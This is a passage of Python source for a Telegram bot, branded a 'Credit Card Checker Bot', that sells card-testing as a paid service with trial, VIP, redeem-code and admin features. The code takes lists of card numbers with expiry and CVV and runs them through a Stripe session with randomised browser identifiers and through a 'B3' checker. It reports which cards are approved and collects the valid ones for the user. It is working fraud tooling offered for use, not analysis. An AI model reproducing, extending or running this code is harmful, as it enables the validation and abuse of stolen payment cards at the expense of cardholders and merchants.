                if hasattr(b3, 'B3Checker'):
                    checker = b3.B3Checker()
                    
                    # Check single card
                    result = checker.check_single_card(card_data)
                    
                    if result.get('error'):
                        await processing_msg.edit_text(
                            f"❌ B3 Checker Error:\n<code>{result['message']}</code>",
                            parse_mode=ParseMode.HTML
                        )
                    else:
                        # Create keyboard with copy button
                        keyboard = [
                            [
                                InlineKeyboardButton(
                                    "📋 Copy Card", 
                                    callback_data=f"copy_{result['card_data']}"
                                )
                            ]
                        ]
                        
                        if result['approved']:
                            keyboard[0].append(
                                InlineKeyboardButton(
                                    "✅ Valid", 
                                    callback_data="valid_card"
                                )
                            )
                        
                        reply_markup = InlineKeyboardMarkup(keyboard)
                        
                        await processing_msg.edit_text(
                            result['formatted'],
                            reply_markup=reply_markup,
                            parse_mode=ParseMode.HTML
                        )
                        
                        # Update user's check count
                        user.check_count += 1
                        self.db.update_user(user)
                    
                else:
                    await processing_msg.edit_text(
                        "❌ B3 Checker not found or has wrong structure.\n"
                        "Make sure b3.py has a 'B3Checker' class."
                    )
                    
            except ImportError:
                await processing_msg.edit_text(
                    "❌ b3.py file not found!\n"
                    "Make sure b3.py is in the same directory."
                )
            except Exception as e:
                logger.error(f"Error loading b3.py: {e}")
                await processing_msg.edit_text(f"❌ Error loading B3 Checker: {str(e)}")
        
        else:
            # No card provided, ask for input
            processing_msg = await update.message.reply_text("⚡ Loading B3 Checker...", parse_mode=ParseMode.HTML)
            
            try:
                import b3
                
                if hasattr(b3, 'B3Checker'):
                    checker = b3.B3Checker()
                    
                    # Ask for card input
                    await processing_msg.edit_text(
                        "🔢 <b>B3 Checker Loaded!</b>\n\n"
                        "Send card in format: <code>cc|mm|yy|cvv</code>\n"
                        "Example: <code>4242424242424242|12|25|123</code>\n\n"
                        "Or use <code>/mb3</code> for multiple cards.\n\n"
                        "The card number will be fully visible and copiable.",
                        parse_mode=ParseMode.HTML
                    )
                    
                    # Store checker in context for later use
                    context.user_data['b3_checker'] = checker
                    context.user_data['awaiting_b3_card'] = True
                    
                else:
                    await processing_msg.edit_text(
                        "❌ B3 Checker not found or has wrong structure.\n"
                        "Make sure b3.py has a 'B3Checker' class."
                    )
                    
            except ImportError:
                await processing_msg.edit_text(
                    "❌ b3.py file not found!\n"
                    "Make sure b3.py is in the same directory."
                )
            except Exception as e:
                logger.error(f"Error loading b3.py: {e}")
                await processing_msg.edit_text(f"❌ Error loading B3 Checker: {str(e)}")
    
    async def mb3_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Check multiple cards using B3 checker"""
        user = await self._get_or_create_user(update.effective_user)
        
        # Check if user has permission (VIP or admin only)
        if user.plan != PlanType.VIP and not user.is_admin:
            await update.message.reply_text(
                f"❌ B3 Multi-Check is for VIP users only!\n"
                f"Your plan: {user.plan.value.upper()}\n"
                f"Contact {ADMIN_USERNAME} to upgrade to VIP."
            )
            return
        
        if not context.args:
            await update.message.reply_text(
                "💳 <b>B3 Multi-Card Checker</b>\n\n"
                "<b>Usage:</b> <code>/mb3</code> (then paste cards)\n"
                "<b>Format:</b> Each card on a new line:\n"
                "<code>cc|mm|yy|cvv\n"
                "cc|mm|yy|cvv\n"
                "cc|mm|yy|cvv</code>\n\n"
                "<b>Max cards:</b> 50\n"
                "<b>Example:</b>\n"
                "<code>/mb3\n"
                "4242424242424242|12|25|123\n"
                "5555555555554444|11|26|456\n"
                "378282246310005|12|27|789</code>\n\n"
                "Or use inline: <code>/mb3 card1 card2 card3</code>",
                parse_mode=ParseMode.HTML
            )
            return
        
        # If cards are provided inline
        cards_text = ' '.join(context.args)
        cards = [card.strip() for card in cards_text.split() if card.strip()]
        
        if len(cards) > MAX_B3_CARDS_PER_CHECK:
            cards = cards[:MAX_B3_CARDS_PER_CHECK]
            await update.message.reply_text(
                f"⚠️ Limited to {MAX_B3_CARDS_PER_CHECK} cards. Checking first {MAX_B3_CARDS_PER_CHECK} cards.",
                parse_mode=ParseMode.HTML
            )
        
        # Generate a unique check ID
        check_id = f"b3_{update.effective_user.id}_{int(time.time())}"
        self.active_checks[check_id] = True
        
        # Create stop button
        stop_button = InlineKeyboardMarkup([
            [InlineKeyboardButton("🛑 Stop Check", callback_data=f"stop_check_{check_id}")]
        ])
        
        processing_msg = await update.message.reply_text(
            f"⚡ Checking {len(cards)} cards with B3...\n\nProgress: 0/{len(cards)}",
            reply_markup=stop_button,
            parse_mode=ParseMode.HTML
        )
        
        try:
            # Try to import and run b3.py
            import b3
            
            # Check if b3.py has the right structure
            if hasattr(b3, 'B3Checker'):
                checker = b3.B3Checker()
                
                results = []
                valid_cards = []
                approved_count = 0
                declined_count = 0
                
                # Check each card with real-time updates
                for i, card_data in enumerate(cards, 1):
                    # Check if user stopped the check
                    if not self.active_checks.get(check_id, True):
                        break
                    
                    # Update progress
                    progress_text = f"⚡ Checking {len(cards)} cards with B3...\n\nProgress: {i}/{len(cards)}"
                    await processing_msg.edit_text(
                        progress_text,
                        reply_markup=stop_button,
                        parse_mode=ParseMode.HTML
                    )
                    
                    # Check single card
                    result = checker.check_single_card(card_data)
                    
                    if result.get('error'):
                        results.append({'error': result['message']})
                    else:
                        results.append(result)
                        if result['approved']:
                            approved_count += 1
                            valid_cards.append(result['card_data'])
                            
                            # Send individual card result
                            keyboard = [
                                [
                                    InlineKeyboardButton(
                                        "📋 Copy Card", 
                                        callback_data=f"copy_{result['card_data']}"
                                    )
                                ]
                            ]
                            
                            reply_markup = InlineKeyboardMarkup(keyboard)
                            
                            await update.message.reply_text(
                                f"✅ Card {i} Approved!\n{result['formatted']}",
                                reply_markup=reply_markup,
                                parse_mode=ParseMode.HTML
                            )
                        else:
                            declined_count += 1
                
                # Remove check from active checks
                if check_id in self.active_checks:
                    del self.active_checks[check_id]
                
                # Update user's check count
                checked_count = len(cards) if self.active_checks.get(check_id, True) else i-1
                user.check_count += checked_count
                self.db.update_user(user)
                
                # Send final summary
                success_rate = (approved_count/checked_count*100) if checked_count > 0 else 0
                
                summary = f"""
<code>┌──────────────────────────────┐
│      B3 MULTI-CHECK RESULTS    │
├──────────────────────────────┤
│ Total Checked ➜ {checked_count}
│ Approved ➜ {approved_count} ✅
│ Declined ➜ {declined_count} ❌
│ Success Rate ➜ {success_rate:.1f}%
│ 
│ Checker ➜ B3 Checker™
│ Dev ➜ @Mr_Proffesser
└──────────────────────────────┘</code>
"""
                
                if valid_cards:
                    summary += f"\n\n<code>✅ VALID CARDS ({len(valid_cards)}):</code>\n"
                    for i, card in enumerate(valid_cards, 1):
                        summary += f"<code>{i}. {card}</code>\n"
                
                await processing_msg.edit_text(
                    summary,
                    parse_mode=ParseMode.HTML
                )
                
            else:
                await processing_msg.edit_text(
                    "❌ B3 Checker not found or has wrong structure.\n"
                    "Make sure b3.py has a 'B3Checker' class."
                )
                
        except ImportError:
            await processing_msg.edit_text(
                "❌ b3.py file not found!\n"
                "Make sure b3.py is in the same directory."
            )
        except Exception as e:
            logger.error(f"Error in B3 multi-check: {e}")
            await processing_msg.edit_text(f"❌ Error: {str(e)}")
            if check_id in self.active_checks:
                del self.active_checks[check_id]
    
    async def mchk_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = await self._get_or_create_user(update.effective_user)
        
        if not context.args:
            await update.message.reply_text(
                f"<b>Usage: /mchk card1 card2 card3</b>\n"
                f"Max cards: {MAX_CARDS_PER_CHECK}\n\n"
                f"<b>Example:</b>\n"
                f"<code>/mchk 4741651674507906|05|33|802 5312600500055826|01|30|769</code>",
                parse_mode=ParseMode.HTML
            )
            return
        
        cards_text = ' '.join(context.args)
        cards = [card.strip() for card in cards_text.split() if card.strip()]
        
        if len(cards) > MAX_CARDS_PER_CHECK:
            cards = cards[:MAX_CARDS_PER_CHECK]
        
        if not cards:
            await update.message.reply_text("❌ No valid cards found!")
            return
        
        if not user.can_check_cards(len(cards)):
            if user.plan == PlanType.TRIAL:
                remaining = 100 - user.check_count
                await update.message.reply_text(
                    f"❌ Trial limit exceeded!\n"
                    f"You can only check {remaining} more cards.\n"
                    f"Contact {ADMIN_USERNAME} to upgrade."
                )
                return
            else:
                await update.message.reply_text(
                    f"❌ Insufficient balance for {len(cards)} cards!\n"
                    f"Your balance: ${user.balance:.2f}"
                )
                return
        
        # Generate a unique check ID
        check_id = f"mchk_{update.effective_user.id}_{int(time.time())}"
        self.active_checks[check_id] = True
        
        # Create stop button
        stop_button = InlineKeyboardMarkup([
            [InlineKeyboardButton("🛑 Stop Check", callback_data=f"stop_check_{check_id}")]
        ])
        
        processing_msg = await update.message.reply_text(
            f"🔍 Checking {len(cards)} cards...\n\nProgress: 0/{len(cards)}",
            reply_markup=stop_button,
            parse_mode=ParseMode.HTML
        )
        
        results = []
        valid_cards = []
        approved_count = 0
        declined_count = 0
        total_time = 0
        
        USER_AGENT = 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36'
        CLIENT_ELEMENT = f"src_{''.join(random.choices(string.digits, k=14))}"
        GUID = f"guid_{''.join(random.choices(string.ascii_lowercase + string.digits, k=10))}"
        MUID = f"muid_{''.join(random.choices(string.ascii_lowercase + string.digits, k=10))}"
        SID = f"sid_{''.join(random.choices(string.ascii_lowercase + string.digits, k=10))}"
        
        try:
            session, pk, ajax_nonce, base_url = self.checker.setup_session(
                USER_AGENT, CLIENT_ELEMENT, GUID, MUID, SID
            )
        except Exception as e:
            await processing_msg.edit_text(f"❌ Session setup failed: {e}")
            return
        
        for i, card_data in enumerate(cards, 1):
            # Check if user stopped the check
            if not self.active_checks.get(check_id, True):
                break
            
            # Update progress
            progress_text = f"🔍 Checking {len(cards)} cards...\n\nProgress: {i}/{len(cards)}"
            await processing_msg.edit_text(
                progress_text,
                reply_markup=stop_button,
                parse_mode=ParseMode.HTML
            )
            
            if '|' in card_data:
                parts = [p.strip() for p in card_data.split('|')]
            else:
                parts = [p.strip() for p in card_data.split()]
            
            if len(parts) < 4:
                results.append({'error': 'Invalid format'})
                continue
            
            cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
            cc_clean = re.sub(r'\D', '', cc)
            
            if len(cc_clean) < 15 or len(cc_clean) > 16:
                results.append({'error': 'Invalid card number'})
                continue
            
            if len(yy) == 2:
                yy_full = f"20{yy}"
            else:
                yy_full = yy
            
            start_time = time.time()
            
            try:
                result = self.checker.check_card(
                    session=session,
                    pk=pk,
                    ajax_nonce=ajax_nonce,
                    base_url=base_url,
                    card_num=cc_clean,
                    card_cvv=cvv,
                    card_yy=yy_full,
                    card_mm=mm,
                    user_ag=USER_AGENT,
                    client_element=CLIENT_ELEMENT,
                    guid=GUID,
                    muid=MUID,
                    sid=SID
                )
                
                processing_time = time.time() - start_time
                total_time += processing_time
                
                if "Your Card was Approved" in result:
                    results.append({'status': 'APPROVED', 'card': cc_clean, 'time': processing_time})
                    valid_cards.append(f"{cc_clean}|{mm}|{yy_full}|{cvv}")
                    approved_count += 1
                    
                    # Get BIN info for approved cards
                    bin_info = self.checker.get_bin_info(cc_clean[:6])
                    
                    # Send individual card result
                    keyboard = [
                        [
                            InlineKeyboardButton(
                                "📋 Copy Card", 
                                callback_data=f"copy_{cc_clean}|{mm}|{yy_full}|{cvv}"
                            )
                        ]
                    ]
                    
                    reply_markup = InlineKeyboardMarkup(keyboard)
                    
                    card_result = f"""
<code>#Stripe_Auth 🔥 [/mchk]
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[ϟ] 𝐂𝐚𝐫𝐝: {cc_clean[:6]}******{cc_clean[-4:]}
[ϟ] 𝐒𝐭𝐚𝐭𝐮𝐬: APPROVED ✅
[ϟ] 𝐑𝐞𝐬𝐩𝐨𝐧𝐬𝐞: APPROVED
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[ϟ] 𝐁𝐢𝐧: {bin_info['brand']} - {bin_info['type']}
[ϟ] 𝐁𝐚𝐧𝐤: {bin_info['bank']} - {bin_info['emoji']}
[ϟ] 𝐂𝐨𝐮𝐧𝐭𝐫𝐲: {bin_info['country']} {bin_info['emoji']}
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[⌥] 𝐓𝐢𝐦𝐞: {processing_time:.2f}s
[⌥] 𝐂𝐡𝐞𝐜𝐤𝐞𝐝 𝐛𝐲: Ninja Predator Pro™
━━━━━━━━━━━━━━━━━━━━━━━━━━━━
[⌤] 𝐁𝐨𝐭 𝐎𝐰𝐧𝐞𝐫: {ADMIN_USERNAME} - 🍀</code>
"""
                    
                    await update.message.reply_text(
                        card_result,
                        reply_markup=reply_markup,
                        parse_mode=ParseMode.HTML
                    )
                else:
                    results.append({'status': 'DECLINED', 'card': cc_clean, 'time': processing_time})
                    declined_count += 1
                
            except Exception as e:
                results.append({'error': str(e)})
        
        # Remove check from active checks
        if check_id in self.active_checks:
            del self.active_checks[check_id]
        
        # Calculate cost and update user
        checked_count = len(cards) if self.active_checks.get(check_id, True) else i-1
        cost = user.deduct_balance(checked_count)
        self.db.update_user(user)
        
        # Send final summary
        success_rate = (approved_count/checked_count*100) if checked_count > 0 else 0
        
        summary = f"""
<code>┌──────────────────────────────┐
│     MULTI-CHECK RESULTS     │
├──────────────────────────────┤
│ Total Checked ➜ {checked_count}
│ Approved ➜ {approved_count} ✅
│ Declined ➜ {declined_count} ❌
│ Success Rate ➜ {success_rate:.1f}%
│ 
│ Cost ➜ ${cost:.2f}
│ Balance ➜ ${user.balance:.2f}
│ User ➜ {user.first_name}
│ Dev ➜ {ADMIN_USERNAME}
└──────────────────────────────┘</code>
"""
        
        if valid_cards:
            summary += f"\n\n<code>✅ VALID CARDS ({len(valid_cards)}):</code>\n"
            for i, card in enumerate(valid_cards, 1):
                summary += f"<code>{i}. {card}</code>\n"
        
        await processing_msg.edit_text(
            summary,
            parse_mode=ParseMode.HTML
        )
    
    async def balance_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = await self._get_or_create_user(update.effective_user)
        
        remaining_trial = 100 - user.check_count if user.plan == PlanType.TRIAL else 0
        
        message = f"""
<b>💰 YOUR BALANCE</b>

➜ Plan: {user.plan.value.upper()}
➜ Balance: <code>${user.balance:.2f}</code>
➜ Checks Used: {user.check_count}
"""
        
        if user.plan == PlanType.TRIAL and remaining_trial > 0:
            message += f"➜ Trial Checks Remaining: {remaining_trial}\n"
        
        message += f"""
<b>📊 Plan Details:</b>
➜ Trial: 100 FREE checks
➜ Basic: ${0.05:.2f} per check
➜ Premium: ${0.03:.2f} per check
➜ VIP: ${0.01:.2f} per check + <b>B3 Checker</b>

💳 <b>Contact {ADMIN_USERNAME} to upgrade!</b>
"""
        
        await update.message.reply_text(message, parse_mode=ParseMode.HTML)
    
    async def plan_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        plans = f"""
<b>📊 PRICING PLANS</b>

<b>🎫 TRIAL PLAN (FREE)</b>
➜ 100 FREE card checks
➜ Basic checking speed
➜ Perfect for testing

<b>🥉 BASIC PLAN</b>
➜ ${0.05:.2f} per card check
➜ Standard checking speed
➜ Basic features

<b>🥈 PREMIUM PLAN</b>
➜ ${0.03:.2f} per card check
➜ High checking speed
➜ Priority checking

<b>👑 VIP PLAN</b>
➜ ${0.01:.2f} per card check
➜ <b>B3 Checker included</b>
➜ <b>Multi-B3 checking</b>
➜ Maximum speed
➜ All features + support

<b>👨‍💻 Contact {ADMIN_USERNAME} for upgrades</b>
"""
        
        await update.message.reply_text(plans, parse_mode=ParseMode.HTML)
    
    async def redeem_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = await self._get_or_create_user(update.effective_user)
        
        if not context.args:
            await update.message.reply_text(
                "Usage: /redeem <CODE>\n"
                "Example: /redeem ABC123XYZ\n\n"
                f"Contact {ADMIN_USERNAME} to get a redeem code."
            )
            return
        
        code = context.args[0].upper().strip()
        
        success, amount, plan = self.db.redeem_code(code, user.user_id)
        
        if success:
            message = f"""
✅ <b>Code Redeemed Successfully!</b>

➕ Amount Added: <code>${amount:.2f}</code>
💰 New Balance: <code>${user.balance + amount:.2f}</code>
"""
            
            if plan:
                plan_name = PlanType(plan).value.upper()
                message += f"📊 New Plan: <b>{plan_name}</b>\n"
            
            message += f"\n🎉 Enjoy using the bot!"
            
            await update.message.reply_text(message, parse_mode=ParseMode.HTML)
        else:
            await update.message.reply_text(
                "❌ Invalid or already redeemed code!\n"
                f"Contact {ADMIN_USERNAME} for assistance."
            )
    
    async def admin_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = await self._get_or_create_user(update.effective_user)
        
        if not user.is_admin:
            await update.message.reply_text("❌ Admin access required!")
            return
        
        admin_help = f"""
<b>👑 ADMIN COMMANDS</b>

<code>/generate AMOUNT [PLAN]</code>
Generate a redeem code
Example: /generate 50.00 vip

<code>/codes</code>
View all generated codes

<code>/users</code>
View all users

<code>/addbalance USER_ID AMOUNT</code>
Add balance to a user

<code>/setplan USER_ID PLAN</code>
Set user plan (trial, basic, premium, vip)

<b>Available Plans:</b>
- trial
- basic
- premium
- vip

<b>Bot Statistics:</b>
- Active checks: {len(self.active_checks)}
- Admin: {ADMIN_USERNAME}
"""
        
        await update.message.reply_text(admin_help, parse_mode=ParseMode.HTML)
    
    async def generate_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = await self._get_or_create_user(update.effective_user)
        
        if not user.is_admin:
            await update.message.reply_text("❌ Admin access required!")
            return
        
        if len(context.args) < 1:
            await update.message.reply_text(
                "Usage: /generate AMOUNT [PLAN]\n"
                "Example: /generate 50.00 vip\n"
                "Example: /generate 25.00 (no plan change)"
            )
            return
        
        try:
            amount = float(context.args[0])
            plan = context.args[1] if len(context.args) > 1 else None
            
            # Validate plan
            if plan and plan not in [p.value for p in PlanType]:
                await update.message.reply_text(
                    f"❌ Invalid plan! Available plans: {', '.join([p.value for p in PlanType])}"
                )
                return
            
            # Generate a random code
            code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=12))
            
            # Save to database
            success = self.db.create_code(code, amount, plan, user.user_id)
            
            if success:
                message = f"""
✅ <b>Code Generated Successfully!</b>

🔑 Code: <code>{code}</code>
💰 Amount: <code>${amount:.2f}</code>
"""
                
                if plan:
                    message += f"📊 Plan: <b>{plan.upper()}</b>\n"
                
                message += f"\n📝 Created by: {user.first_name}"
                
                await update.message.reply_text(message, parse_mode=ParseMode.HTML)
            else:
                await update.message.reply_text("❌ Failed to generate code!")
        
        except ValueError:
            await update.message.reply_text("❌ Invalid amount! Use numbers only.")
    
    async def users_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = await self._get_or_create_user(update.effective_user)
        
        if not user.is_admin:
            await update.message.reply_text("❌ Admin access required!")
            return
        
        users = self.db.get_all_users()
        
        if not users:
            await update.message.reply_text("No users found.")
            return
        
        message = f"""
<b>👥 USERS LIST</b>
Total Users: {len(users)}

"""
        
        for i, u in enumerate(users[:20], 1):  # Show first 20 users
            message += f"""
<code>{i}. ID: {u['user_id']}
   Name: {u['first_name']}
   Username: {u['username']}
   Balance: ${u['balance']:.2f}
   Plan: {u['plan'].upper()}
   Checks: {u['check_count']}
   Admin: {'✅' if u['is_admin'] else '❌'}</code>
━━━━━━━━━━━━━━━━━━━━
"""
        
        if len(users) > 20:
            message += f"\n... and {len(users) - 20} more users."
        
        await update.message.reply_text(message, parse_mode=ParseMode.HTML)
    
    async def codes_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = await self._get_or_create_user(update.effective_user)
        
        if not user.is_admin:
            await update.message.reply_text("❌ Admin access required!")
            return
        
        codes = self.db.get_all_codes()
        
        if not codes:
            await update.message.reply_text("No codes found.")
            return
        
        message = f"""
<b>🔑 REDEEM CODES</b>
Total Codes: {len(codes)}

"""
        
        active_codes = [c for c in codes if c['is_active']]
        redeemed_codes = [c for c in codes if not c['is_active']]
        
        if active_codes:
            message += f"\n<b>✅ ACTIVE CODES ({len(active_codes)}):</b>\n"
            for i, code in enumerate(active_codes[:10], 1):
                message += f"""
<code>{i}. Code: {code['code']}
   Amount: ${code['amount']:.2f}
   Plan: {code['plan'] or 'None'}
   Created: {code['created_at'][:10]}</code>
━━━━━━━━━━━━━━━━━━━━
"""
        
        if redeemed_codes:
            message += f"\n<b>💰 REDEEMED CODES ({len(redeemed_codes)}):</b>\n"
            for i, code in enumerate(redeemed_codes[:5], 1):
                message += f"""
<code>{i}. Code: {code['code']}
   Amount: ${code['amount']:.2f}
   Redeemed by: {code['redeemed_by']}
   Date: {code['redeemed_at'][:10] if code['redeemed_at'] else 'N/A'}</code>
━━━━━━━━━━━━━━━━━━━━
"""
        
        await update.message.reply_text(message, parse_mode=ParseMode.HTML)
    
    async def addbalance_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = await self._get_or_create_user(update.effective_user)
        
        if not user.is_admin:
            await update.message.reply_text("❌ Admin access required!")
            return
        
        if len(context.args) < 2:
            await update.message.reply_text(
                "Usage: /addbalance USER_ID AMOUNT\n"
                "Example: /addbalance 123456789 50.00"
            )
            return
        
        try:
            target_id = int(context.args[0])
            amount = float(context.args[1])
            
            target_user = self.db.get_user(target_id)
            if not target_user:
                await update.message.reply_text("❌ User not found!")
                return
            
            # Update balance
            target_user.balance += amount
            self.db.update_user(target_user)
            
            await update.message.reply_text(
                f"✅ Added ${amount:.2f} to user {target_id}\n"
                f"New balance: ${target_user.balance:.2f}"
            )
        
        except ValueError:
            await update.message.reply_text("❌ Invalid user ID or amount!")
    
    async def setplan_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = await self._get_or_create_user(update.effective_user)
        
        if not user.is_admin:
            await update.message.reply_text("❌ Admin access required!")
            return
        
        if len(context.args) < 2:
            await update.message.reply_text(
                "Usage: /setplan USER_ID PLAN\n"
                "Available plans: trial, basic, premium, vip\n"
                "Example: /setplan 123456789 vip"
            )
            return
        
        try:
            target_id = int(context.args[0])
            plan = context.args[1].lower()
            
            # Validate plan
            if plan not in [p.value for p in PlanType]:
                await update.message.reply_text(
                    f"❌ Invalid plan! Available: {', '.join([p.value for p in PlanType])}"
                )
                return
            
            target_user = self.db.get_user(target_id)
            if not target_user:
                await update.message.reply_text("❌ User not found!")
                return
            
            # Update plan
            target_user.plan = PlanType(plan)
            self.db.update_user(target_user)
            
            await update.message.reply_text(
                f"✅ User {target_id} plan updated to {plan.upper()}"
            )
        
        except ValueError:
            await update.message.reply_text("❌ Invalid user ID!")
    
    async def help_command(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        user = await self._get_or_create_user(update.effective_user)
        
        help_text = f"""
<b>🤖 CREDIT CARD CHECKER BOT</b>
<code>Professional Edition</code>

<b>📋 MAIN COMMANDS:</b>
<code>/start</code> ➜ Start the bot
<code>/chk card</code> ➜ Check single card
<code>/b3 card</code> ➜ Check with B3 (VIP only)
<code>/mb3 cards</code> ➜ Multi B3 check (VIP only)
<code>/mchk cards</code> ➜ Check multiple cards (max {MAX_CARDS_PER_CHECK})
<code>/balance</code> ➜ Check your balance
<code>/plan</code> ➜ View pricing plans
<code>/redeem CODE</code> ➜ Redeem a code
<code>/help</code> ➜ Show this help

<b>💳 CARD FORMAT:</b>
<code>cc|mm|yy|cvv</code>
Example: <code>4741651674507906|05|33|802</code>

<b>🎫 FREE TRIAL:</b>
➜ 100 FREE card checks
➜ No payment required

<b>👑 VIP FEATURES:</b>
➜ B3 Checker
➜ Multi-B3 checking (up to {MAX_B3_CARDS_PER_CHECK} cards)
➜ Lower prices
"""
        
        if user.is_admin:
            help_text += f"""

<b>👑 ADMIN COMMANDS:</b>
<code>/admin</code> ➜ Admin help
<code>/generate AMOUNT [PLAN]</code> ➜ Generate code
<code>/codes</code> ➜ View all codes
<code>/users</code> ➜ View all users
<code>/addbalance USER_ID AMOUNT</code> ➜ Add balance
<code>/setplan USER_ID PLAN</code> ➜ Set user plan
"""
        
        help_text += f"""

<b>👨‍💻 Developer:</b> {ADMIN_USERNAME}
"""
        
        await update.message.reply_text(help_text, parse_mode=ParseMode.HTML)
    
    async def handle_message(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        text = update.message.text.strip()
        user = await self._get_or_create_user(update.effective_user)
        
        # Handle B3 checker card input (single card mode)
        if context.user_data.get('awaiting_b3_card', False):
            # Process B3 checker card
            checker = context.user_data.get('b3_checker')
            if checker:
                processing_msg = await update.message.reply_text("🔍 Checking with B3...", parse_mode=ParseMode.HTML)
                
                try:
                    # Check single card
                    result = checker.check_single_card(text)
                    
                    if result.get('error'):
                        await processing_msg.edit_text(
                            f"❌ B3 Checker Error:\n<code>{result['message']}</code>",
                            parse_mode=ParseMode.HTML
                        )
                    else:
                        # Create keyboard with copy button
                        keyboard = [
                            [
                                InlineKeyboardButton(
                                    "📋 Copy Card", 
                                    callback_data=f"copy_{result['card_data']}"
                                )
                            ]
                        ]
                        
                        if result['approved']:
                            keyboard[0].append(
                                InlineKeyboardButton(
                                    "✅ Valid", 
                                    callback_data="valid_card"
                                )
                            )
                        
                        reply_markup = InlineKeyboardMarkup(keyboard)
                        
                        await processing_msg.edit_text(
                            result['formatted'],
                            reply_markup=reply_markup,
                            parse_mode=ParseMode.HTML
                        )
                        
                        # Update user's check count
                        user.check_count += 1
                        self.db.update_user(user)
                    
                    # Clear B3 state
                    context.user_data['awaiting_b3_card'] = False
                    context.user_data['b3_checker'] = None
                    
                except Exception as e:
                    await processing_msg.edit_text(f"❌ B3 Checker Error: {str(e)}")
            return
        
        # Handle inline B3 check (when user pastes card after /b3 command with card)
        elif '|' in text and len(text.split('|')) >= 4:
            # Check if user is VIP
            if user.plan == PlanType.VIP or user.is_admin:
                await update.message.reply_text(
                    "💳 <b>Card detected!</b>\n"
                    "To check this card with B3, use: <code>/b3 " + text + "</code>\n"
                    "To check multiple cards: <code>/mb3</code> then paste all cards\n\n"
                    "To check with regular checker: <code>/chk " + text + "</code>",
                    parse_mode=ParseMode.HTML
                )
            else:
                await update.message.reply_text(
                    "💳 <b>Card detected!</b>\n"
                    "To check this card, use: <code>/chk " + text + "</code>\n\n"
                    "B3 Checker is for VIP users only!",
                    parse_mode=ParseMode.HTML
                )
        
        # Handle multi-line input for B3 multi-check
        elif '\n' in text and (user.plan == PlanType.VIP or user.is_admin):
            # Count card-like lines
            card_lines = [line.strip() for line in text.split('\n') if '|' in line and len(line.split('|')) >= 4]
            
            if len(card_lines) > 1:
                await update.message.reply_text(
                    f"🔢 <b>Multiple cards detected ({len(card_lines)})!</b>\n\n"
                    f"To check these cards with B3: <code>/mb3</code> then paste cards\n"
                    f"Max cards: {MAX_B3_CARDS_PER_CHECK}\n\n"
                    f"To check with regular checker: <code>/mchk {' '.join(card_lines[:3])}...</code>",
                    parse_mode=ParseMode.HTML
                )
    
    async def _get_or_create_user(self, telegram_user):
        user = self.db.get_user(telegram_user.id)
        
        if not user:
            user = self.db.create_user(
                telegram_user.id,
                telegram_user.username or "",
                telegram_user.first_name or "User"
            )
        
        if telegram_user.id == ADMIN_USER_ID:
            if not user.is_admin:
                user.is_admin = True
                self.db.update_user(user)
        
        return user
    
    def run(self):
        print("""
╔══════════════════════════════════════════════════════════════╗
║      🤖 CREDIT CARD CHECKER BOT - PROFESSIONAL EDITION      ║
║                                                              ║
║        🔥 EXACT stripe1.py Mechanism • Real Stripe API      ║
║        ⚡ B3 Checker • Multi-Card B3 Checking              ║
║        💰 Balance System • Redeem Codes                   ║
║        👑 Admin Panel • Full Control                      ║
║        🛑 Stop Button • Real-time Results                 ║
║                                                              ║
║        👨‍💻 Developer: @Mr_Proffesser                        ║
║        📧 Contact for support & updates                     ║
╚══════════════════════════════════════════════════════════════╝
""")
        
        print("🚀 Starting bot...")
        print(f"📁 Database: {DATABASE_FILE}")
        print(f"👑 Admin ID: {ADMIN_USER_ID}")
        print(f"⚡ B3 Checker: Enabled (VIP only)")
        print(f"🔢 Max B3 cards: {MAX_B3_CARDS_PER_CHECK}")
        print(f"🔢 Max regular cards: {MAX_CARDS_PER_CHECK}")
        print("✅ Bot is running! Press Ctrl+C to stop")
        print("=" * 60)
        
        self.application.run_polling(allowed_updates=Update.ALL_TYPES)

# ============================ MAIN ============================
if __name__ == "__main__":
    try:
        bot = CardCheckerBot()
        bot.run()
    except KeyboardInterrupt:
        print("\n🛑 Bot stopped by user")
    except Exception as e:
        print(f"❌ Fatal error: {e}")
        import traceback
        traceback.print_exc()
